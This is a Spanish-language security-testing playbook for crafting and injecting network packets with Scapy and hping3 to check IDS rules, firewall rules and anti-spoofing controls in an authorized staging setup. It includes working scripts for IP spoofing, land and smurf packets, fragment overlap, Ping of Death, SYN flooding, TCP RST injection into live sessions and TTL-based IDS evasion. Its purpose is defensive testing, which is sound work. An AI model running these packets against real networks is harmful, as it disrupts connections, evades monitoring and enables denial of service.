---
name: realizacion-de-ataque-de-inyeccion-de-paquetes
description: 'Construye e inyecta paquetes de red personalizados mediante Scapy, hping3 y Nemesis durante evaluaciones de seguridad autorizadas para probar reglas de firewall, detección de IDS, manejo de protocolos y resiliencia de la pila de red frente a tráfico malformado y suplantado.

  '
domain: cybersecurity
subdomain: network-security
tags:
- seguridad-de-red
- inyeccion-de-paquetes
- scapy
- hping3
- pruebas-de-protocolos
nist_csf:
- PR.IR-01
- DE.CM-01
- ID.AM-03
- PR.DS-02
mitre_attack:
- T1046
- T1040
- T1557
- T1071
- T1055
---
# Realización de ataque de inyección de paquetes

## Cuándo usar

- Al probar reglas de IDS/IPS inyectando tráfico que debería activar firmas de detección específicas
- Al validar reglas de firewall construyendo paquetes con banderas, direcciones de origen y cargas útiles específicas
- Al evaluar la resiliencia de la pila de red ante paquetes malformados, ataques de fragmentación y violaciones de protocolo
- Al simular tráfico suplantado para probar controles anti-spoofing (BCP38, uRPF)
- Al ejecutar inyección de reinicio TCP (TCP reset) para evaluar la resiliencia de conexiones y escenarios de secuestro de sesión

**No usar** para ataques de denegación de servicio contra sistemas de producción, para suplantar tráfico con el fin de incriminar a terceros ni sin autorización explícita sobre la red objetivo.

## Requisitos previos

- Autorización por escrito que especifique los objetivos dentro del alcance y las técnicas de inyección de paquetes aprobadas
- Scapy, hping3 y Nemesis instalados en la plataforma de pruebas
- Privilegios root/sudo para el acceso a sockets sin procesar (raw sockets) y construcción de paquetes
- Wireshark o tcpdump en el lado objetivo para verificar la entrega de paquetes
- Conocimiento de los detalles internos del protocolo TCP/IP, campos de encabezado y combinaciones de banderas

## Flujo de trabajo

### Paso 1: Construir y enviar paquetes de prueba básicos con Scapy

```python
#!/usr/bin/env python3
"""Basic packet injection examples using Scapy for authorized testing."""

from scapy.all import *

# TCP SYN packet (port scan simulation)
syn = IP(dst="10.10.20.10") / TCP(dport=80, flags="S", seq=1000)
response = sr1(syn, timeout=2, verbose=0)
if response and response.haslayer(TCP):
    if response[TCP].flags == "SA":
        print(f"[*] Port 80 is OPEN (SYN-ACK received)")
    elif response[TCP].flags == "RA":
        print(f"[*] Port 80 is CLOSED (RST-ACK received)")

# TCP XMAS scan packet (all flags set)
xmas = IP(dst="10.10.20.10") / TCP(dport=80, flags="FPU")
send(xmas, verbose=0)
print("[*] XMAS packet sent (should trigger IDS)")

# NULL scan packet (no flags)
null = IP(dst="10.10.20.10") / TCP(dport=80, flags="")
send(null, verbose=0)
print("[*] NULL packet sent")

# Crafted ICMP packet with custom payload
icmp_custom = IP(dst="10.10.20.10") / ICMP(type=8) / Raw(load="SECURITY_TEST_PAYLOAD")
send(icmp_custom, verbose=0)
print("[*] Custom ICMP packet sent")

# UDP packet to test firewall rules
udp_test = IP(dst="10.10.20.10") / UDP(dport=53) / DNS(rd=1, qd=DNSQR(qname="test.example.com"))
response = sr1(udp_test, timeout=2, verbose=0)
if response:
    print(f"[*] DNS response received from {response[IP].src}")
```

### Paso 2: Suplantación de IP y validación anti-spoofing

```python
#!/usr/bin/env python3
"""Test anti-spoofing controls with spoofed source IP packets."""

from scapy.all import *

# Spoofed source IP (should be blocked by BCP38/uRPF)
spoofed_syn = IP(src="192.0.2.100", dst="10.10.20.10") / TCP(dport=80, flags="S")
send(spoofed_syn, verbose=0)
print("[*] Sent SYN with spoofed source 192.0.2.100")

# Land attack test (source = destination)
land = IP(src="10.10.20.10", dst="10.10.20.10") / TCP(sport=80, dport=80, flags="S")
send(land, verbose=0)
print("[*] Land attack packet sent (src==dst)")

# Smurf attack test (ICMP to broadcast with spoofed source)
smurf = IP(src="10.10.20.10", dst="10.10.20.255") / ICMP(type=8)
send(smurf, verbose=0)
print("[*] Smurf test packet sent (ICMP to broadcast)")

# IP fragment overlap test
frag1 = IP(dst="10.10.20.10", flags="MF", frag=0) / TCP(dport=80, flags="S") / Raw(load="A"*24)
frag2 = IP(dst="10.10.20.10", frag=2) / Raw(load="B"*24)  # Overlapping fragment
send(frag1, verbose=0)
send(frag2, verbose=0)
print("[*] Overlapping IP fragments sent")
```

### Paso 3: Manipulación de sesiones TCP

```bash
# TCP RST injection to test connection resilience
# Using hping3 to send RST packets
sudo hping3 -S -p 80 --rst -c 5 10.10.20.10

# SYN flood test (limited volume for testing, not DoS)
sudo hping3 -S --flood -V -p 80 -c 100 10.10.20.10
# Note: --flood sends at maximum rate; -c 100 limits to 100 packets

# Test TCP window manipulation
sudo hping3 -S -p 80 -w 0 -c 5 10.10.20.10  # Zero window
sudo hping3 -S -p 80 -w 65535 -c 5 10.10.20.10  # Max window

# Idle scan probe (to test if a host can be used as zombie)
sudo hping3 -SA -p 80 -c 3 10.10.20.10
# Check IP ID values in response for predictability
```

```python
#!/usr/bin/env python3
"""TCP RST injection to test session resilience."""

from scapy.all import *

# Sniff for an active TCP connection and inject RST
def rst_inject(pkt):
    if pkt.haslayer(TCP) and pkt[TCP].flags == "A":
        rst = IP(
            src=pkt[IP].dst,
            dst=pkt[IP].src
        ) / TCP(
            sport=pkt[TCP].dport,
            dport=pkt[TCP].sport,
            seq=pkt[TCP].ack,
            flags="R"
        )
        send(rst, verbose=0)
        print(f"[*] RST injected: {pkt[IP].src}:{pkt[TCP].sport} -> {pkt[IP].dst}:{pkt[TCP].dport}")

# Sniff for 10 packets and attempt RST injection
print("[*] Listening for TCP ACK packets to inject RST...")
sniff(filter="tcp and host 10.10.20.10", prn=rst_inject, count=10, iface="eth0")
```

### Paso 4: Pruebas de anomalías de protocolo

```python
#!/usr/bin/env python3
"""Protocol anomaly packets for IDS/firewall testing."""

from scapy.all import *

target = "10.10.20.10"

# Ping of Death (oversized ICMP - should be blocked)
pod = IP(dst=target) / ICMP() / Raw(load="X" * 65500)
send(fragment(pod), verbose=0)
print("[*] Ping of Death fragments sent")

# Tiny fragment attack (TCP header split across fragments)
tiny_frag = IP(dst=target, flags="MF", frag=0) / Raw(load=bytes(TCP(dport=80, flags="S"))[:8])
tiny_frag2 = IP(dst=target, frag=1) / Raw(load=bytes(TCP(dport=80, flags="S"))[8:])
send(tiny_frag, verbose=0)
send(tiny_frag2, verbose=0)
print("[*] Tiny fragment attack packets sent")

# Invalid TCP flag combinations
invalid_flags = [
    ("SYN+FIN", "SF"),
    ("SYN+RST", "SR"),
    ("FIN only (no session)", "F"),
    ("All flags", "FSRPAUEC"),
]

for name, flags in invalid_flags:
    pkt = IP(dst=target) / TCP(dport=80, flags=flags)
    send(pkt, verbose=0)
    print(f"[*] Sent packet with invalid flags: {name}")

# TTL-based evasion (packets that expire before reaching IDS)
# Assumes IDS is 2 hops away, target is 5 hops
ttl_evade = IP(dst=target, ttl=3) / TCP(dport=80, flags="S")
send(ttl_evade, verbose=0)
print("[*] Low-TTL evasion packet sent (TTL=3)")

# IP options padding
ip_opts = IP(dst=target, options=[IPOption_RR()]) / TCP(dport=80, flags="S")
send(ip_opts, verbose=0)
print("[*] Packet with IP Record Route option sent")
```

### Paso 5: Verificar la detección del IDS

```bash
# Check Snort/Suricata for alerts triggered by injected packets
grep -i "xmas\|null\|land\|smurf\|ping.of.death\|fragment" /var/log/suricata/eve.json | \
  python3 -m json.tool | head -50

# Expected IDS alerts:
# - XMAS scan detected (SID: 2100330)
# - NULL scan detected (SID: 2100331)
# - Land attack detected
# - Smurf attack detected
# - Fragmentation anomaly
# - Invalid TCP flags

# Verify firewall dropped spoofed packets
sudo iptables -L -n -v | grep -i drop

# Check for fragmentation reassembly errors
dmesg | grep -i "fragment\|frag"
```

### Paso 6: Documentar los resultados

```bash
# Generate test results summary
cat > packet_injection_report.txt << 'EOF'
Packet Injection Test Results
=============================
Date: $(date)
Target: 10.10.20.10
Tester: Security Assessment Team

Test 1: TCP XMAS Scan
  IDS Detection: YES (Suricata SID 2100330)
  Firewall Action: Dropped

Test 2: IP Spoofing (192.0.2.100)
  uRPF Block: YES (packet dropped at edge router)
  IDS Detection: YES (source not in HOME_NET)

Test 3: Fragmentation Overlap
  IDS Detection: YES (stream reassembly anomaly)
  Target Response: Fragments dropped by OS

Test 4: Invalid TCP Flags
  IDS Detection: YES (SYN+FIN, SYN+RST flagged)
  Firewall Action: Dropped
EOF
```

## Conceptos clave

| Término | Definición |
|---------|------------|
| **Inyección de paquetes** | Construcción y envío de paquetes de red con valores de encabezado, cargas útiles o combinaciones de banderas específicas para probar controles de seguridad de red |
| **Suplantación de IP (IP Spoofing)** | Establecimiento de una dirección IP de origen falsa en paquetes construidos para probar controles anti-spoofing (BCP38, uRPF) o hacerse pasar por otro host |
| **Inyección de TCP RST** | Envío de paquetes TCP RST falsificados para finalizar conexiones establecidas, evaluando la resiliencia de las sesiones y las defensas contra reinicios de conexión |
| **Ataque de fragmentación** | Explotación de la fragmentación IP para dividir cargas útiles maliciosas en fragmentos y evadir la inspección de paquetes que no reensambla fragmentos |
| **uRPF (Unicast Reverse Path Forwarding)** | Mecanismo anti-spoofing a nivel de router que descarta paquetes si la IP de origen no es enrutable de regreso a través de la interfaz de entrada |
| **BCP38 (Network Ingress Filtering)** | Práctica recomendada para prevenir la suplantación de IP en los bordes de red filtrando paquetes cuyas direcciones de origen no pertenecen a la red |

## Herramientas y sistemas

- **Scapy**: Biblioteca de manipulación de paquetes en Python para crear paquetes de red arbitrarios con control total sobre todos los encabezados de protocolo
- **hping3**: Generador de paquetes de línea de comandos compatible con TCP, UDP e ICMP con control sobre banderas, TTL, tamaño de ventana y tasa de envío
- **Nemesis**: Herramienta de inyección de paquetes de red compatible con Ethernet, ARP, IP, TCP, UDP, ICMP, DNS y otros protocolos
- **tcpreplay**: Herramienta para reproducir archivos PCAP capturados a tasas controladas con el fin de probar reglas de IDS frente a patrones de tráfico conocidos
- **Nping**: Herramienta de generación de paquetes de Nmap para construir sondas con encabezados TCP/UDP/ICMP arbitrarios

## Escenarios comunes

### Escenario: Validación de reglas de IDS tras el despliegue

**Contexto**: Un equipo de SOC desplegó nuevas reglas de Suricata para detectar técnicas de reconocimiento y evasión. Necesitan validar que las reglas se activen correctamente antes de pasar a producción. Las pruebas se realizan en un entorno de staging que replica la red de producción.

**Enfoque**:
1. Construir paquetes de escaneo XMAS, NULL y FIN con Scapy y enviarlos a los objetivos de prueba para verificar las reglas de detección de escaneos
2. Generar paquetes con combinaciones inválidas de banderas TCP (SYN+FIN, SYN+RST) para probar las reglas de anomalías de protocolo
3. Enviar paquetes ICMP sobredimensionados y cargas útiles fragmentadas para probar las reglas de detección de fragmentación
4. Inyectar paquetes con direcciones IP de origen suplantadas para verificar que las reglas anti-spoofing se activen correctamente
5. Enviar paquetes de inyección TCP RST durante una sesión HTTP activa para probar la detección de interrupción de sesión
6. Verificar que todas las alertas esperadas de Suricata aparezcan en el registro JSON EVE con la severidad y metadatos correctos
7. Documentar qué reglas se activaron, cuáles no y recomendar ajustes para cualquier brecha detectada

**Errores comunes**:
- Enviar paquetes de inyección demasiado rápido y saturar la red de prueba o el sensor IDS
- Construir paquetes con cálculos de suma de verificación (checksum) incorrectos, lo que provoca que se descarten silenciosamente antes de llegar al IDS
- No tener en cuenta los firewalls con estado (stateful) que descartan paquetes fuera de estado antes de que lleguen al IDS para su inspección
- Realizar pruebas desde detrás de un NAT que modifica los puertos de origen y altera las secuencias TCP construidas

## Formato de salida

```
## Packet Injection Test Report

**Target**: 10.10.20.10 (test-server-01)
**IDS Sensor**: suricata-staging-01
**Test Date**: 2024-03-15

### Test Matrix

| Test | Packet Type | Expected Detection | Actual Result |
|------|-------------|-------------------|---------------|
| 1 | TCP XMAS Scan | SID 2100330 | DETECTED |
| 2 | TCP NULL Scan | SID 2100331 | DETECTED |
| 3 | SYN+FIN Invalid | SID 2100332 | DETECTED |
| 4 | IP Spoofed Source | SID 2003000 | DETECTED |
| 5 | Land Attack | SID 2100333 | NOT DETECTED |
| 6 | Fragment Overlap | SID 2200001 | DETECTED |
| 7 | Ping of Death | SID 2100334 | DETECTED |
| 8 | TCP RST Injection | Custom SID | NOT DETECTED |

### Detection Rate: 6/8 (75%)

### Gaps Identified
1. Land attack (src==dst) not detected -- add rule SID 2100333
2. TCP RST injection not detected -- create custom rule for out-of-window RST
```